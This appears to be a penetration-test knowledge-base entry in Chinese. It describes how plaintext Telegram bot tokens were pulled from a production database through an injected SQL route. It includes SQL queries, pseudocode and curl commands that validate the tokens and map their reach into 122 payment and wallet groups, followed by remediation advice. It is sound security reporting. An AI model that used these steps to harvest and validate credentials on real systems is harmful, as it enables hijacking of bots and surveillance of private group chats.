# chat-fly 生产库 ans_im_bot 明文 Telegram bot token → 122 个支付/钱包运营群

关联：kb#39697（Nacos 匿名读配置拿 PG 凭据）、kb#39674（APISIX etcd 无鉴权注入 serverless 只读 SQL 通道）、kb#4547（Telegram bot token 只读验证四步的通用方法论）。
差异：kb#4547 的入口是**前端 bundle 硬编码**；本条入口是**生产库表明文存储**，且额外给出「bot 已加入哪些群」的量化方法与隐私模式的判据。

## 0. 拓扑

```
PostgreSQL 10.2.23.93:5432 (schema ansiox)
  ├─ public.ans_im_bot    : id, name, im_bot_type, status, enterprise_id, token(明文 46), webhook, is_register
  └─ public.ans_im_group  : im_bot_id, 群成员/群元数据 ...
        ↓ token
api.telegram.org/bot<token>/...   ← Bot API
        ↑ webhook（生产指向）
https://apiv2.<domain>/v1/webhook/bot/<ans_im_bot.id>
```

## 1. 前置

1. 一条对 ansiox 生产库的**只读** SQL 通道。本环境形态：`GET https://apiv2.<domain>/zzpg2?q=<base64(sql)>`（由 APISIX 注入 serverless-pre-function 路由实现，见 kb#39674 / kb#39697）。
2. 执行机能直连 `api.telegram.org`（HTTPS 443）。
3. 本地有系统代理/TUN 时一律 `curl --noproxy '*'`，Python 用 `trust_env=False`。
4. 纪律：只读。不要 `deleteWebhook` / `setWebhook` / `sendMessage` / `getUpdates`。

## 2. 定位 token（SQL 侧，先掩码）

```sql
SELECT id, name, im_bot_type, status, enterprise_id,
       left(token, 8) AS tok_prefix, length(token) AS tok_len,
       right(token, 2) AS tok_tail, webhook, is_register
FROM ans_im_bot
ORDER BY id;
```

判定：
- 5 行全部 `im_bot_type=telegram`、`status=1`、`is_register=t`；
- `tok_len=46`（形如 `<bot_id 8~10 位>:<35 位 [A-Za-z0-9_-]>`），库里**无加密列、无掩码**，token 列本身就是可用的原文；
- `webhook` 指向 `https://apiv2.<domain>/v1/webhook/bot/<id>` → 这些 bot 是平台当前生产配置。

样本（掩码形式，原值不入库）：

| id | name | enterprise | token 前缀 | webhook |
|---|---|---|---|---|
| 2064902456303009792 | hangbot（getMe 的 username 为 walletChat1Bot） | 50系统 | 89017926…mg | /v1/webhook/bot/2064902456303009792 |
| 2092241120490311680 | chat50pay_bot | 50系统 | 89199665…d8 | /v1/webhook/bot/2092241120490311680 |
| 2092255442520129536 | chat234pay_bot | 234系统 | 89734102…ts | /v1/webhook/bot/2092255442520129536 |
| 2092255778760704000 | chat808pay_bot | 808系统 | 89374469…uc | /v1/webhook/bot/2092255778760704000 |
| 2092256586835316736 | chat988pay_bot | 988系统 | 88533282…wM | /v1/webhook/bot/2092256586835316736 |

取原文时**只在内存/管道里用**，不要写进产物文件：

```python
# 伪代码：取原文 → 直接喂给 Bot API，不回显
row = query("SELECT id, token FROM ans_im_bot WHERE status=1 AND im_bot_type='telegram'")
for bot_id, token in row:
    r = get(f"https://api.telegram.org/bot{token}/getMe")
    print(bot_id, r["ok"], r["result"]["username"], r["result"]["can_read_all_group_messages"])
```

## 3. 验活：getMe / getWebhookInfo

```bash
# 每 token 每方法 1 次，间隔 ≥1.3s，避免 429
curl -s --noproxy '*' "https://api.telegram.org/bot<TOKEN>/getMe"
curl -s --noproxy '*' "https://api.telegram.org/bot<TOKEN>/getWebhookInfo"
```

实测回显（脱敏）：

```json
// getMe
{"ok":true,"result":{"id":8901792627,"is_bot":true,"username":"walletChat1Bot",
 "can_join_groups":true,"can_read_all_group_messages":true}}

// getWebhookInfo
{"ok":true,"result":{"url":"https://apiv2.<domain>/v1/webhook/bot/2092241120490311680",
 "pending_update_count":0,"max_connections":40,"ip_address":"172.66.149.207",
 "last_error_message":"Wrong response from the webhook: 500 Internal Server Error"}}
```

判据：
- `ok:true` → token 有效，等价于拥有该 bot **全部 Bot API 权限**；
- `can_read_all_group_messages:true` → 隐私模式关闭，bot 可读所在群的全部消息（不止 @ 与 /command）；
- `webhook.url` 落在目标自有域名 → 生产在用，不是废弃测试值；
- 顺带可看出平台自身 webhook 有故障（500 / Read timeout），属于旁证但不影响 token 有效性。

## 4. 影响面量化：这些 bot 在哪些群

```sql
SELECT im_bot_id, count(*) FROM ans_im_group GROUP BY 1 ORDER BY 2 DESC;
-- 2092255778760704000|35   (808)
-- 2092241120490311680|33   (50)
-- 2092256586835316736|33   (988)
-- 2092255442520129536|21   (234)   合计 122
```

业务属性判定：

```sql
SELECT im_bot_id, name FROM ans_im_group
WHERE name ~* '钱包|USDT|PAY|对接|费率|代付' ORDER BY 1;
-- 100 / 122 命中；示例「508140 -50钱包【芒果】」
--          「NB 50PAY 508204 牛博 vs 50钱包【欧易 全部 第二档+0.16】」
```

结论口径：token 泄露的直接后果不是「一个通知机器人失效」，而是
**122 个支付/钱包运营群的消息面（可读全部群消息）与发言面（可冒充 bot 发消息）同时失陷**，
其中 4 个运营 bot 分别对应 50/234/808/988 四个 PAY 品牌线。

## 5. 能力边界（只读验证能证到哪）

已证：
- token 有效（5/5 getMe ok）；
- bot 已实际加入 122 个群（库内关系表 + getMe 的 can_join_groups）；
- 隐私模式关闭 → 新入站消息可被 bot 读取；
- 可改 webhook（getWebhookInfo 成功即证对 bot 的控制面可用）。

未做（也**不应**在未授权时做）：
- `setWebhook` 改道 → 会中断平台自身 webhook，且立即把生产消息流引到验证者服务器；
- `sendMessage` → 群内可见，属写操作；
- `getUpdates` → webhook 模式下 409（5/5 都是），且可能抢占队列；
- Bot API 无法回溯历史消息，泄露窗口内的历史聊天内容不在只读可证范围内。

报告写法：写「持有 token 即可 setWebhook 持续接收 122 个群的全部新消息、并以 bot 身份发言」，
不写「已劫持」。定级 high；若这些群里确认含真实交易/资金指令，可上调。

## 6. 修复建议

1. `ans_im_bot.token` 加密存储（KMS/列级加密），应用侧解密，DB 导出与备份脱敏；
2. BotFather revoke 全部 5 个 token 并轮换，检查 webhook secret_token；
3. 收敛 `can_read_all_group_messages`（BotFather 重新开启隐私模式），运营 bot 只保留必要权限；
4. 排查泄露窗口内是否出现非预期 `setWebhook` / `sendMessage`（Bot API 无审计日志，只能靠群内行为与 webhook 变更记录）；
5. 限制能读 ansiox 的通道：Nacos 鉴权、APISIX admin/etcd 鉴权（本次泄露的根因链在 kb#39697 / kb#39674）。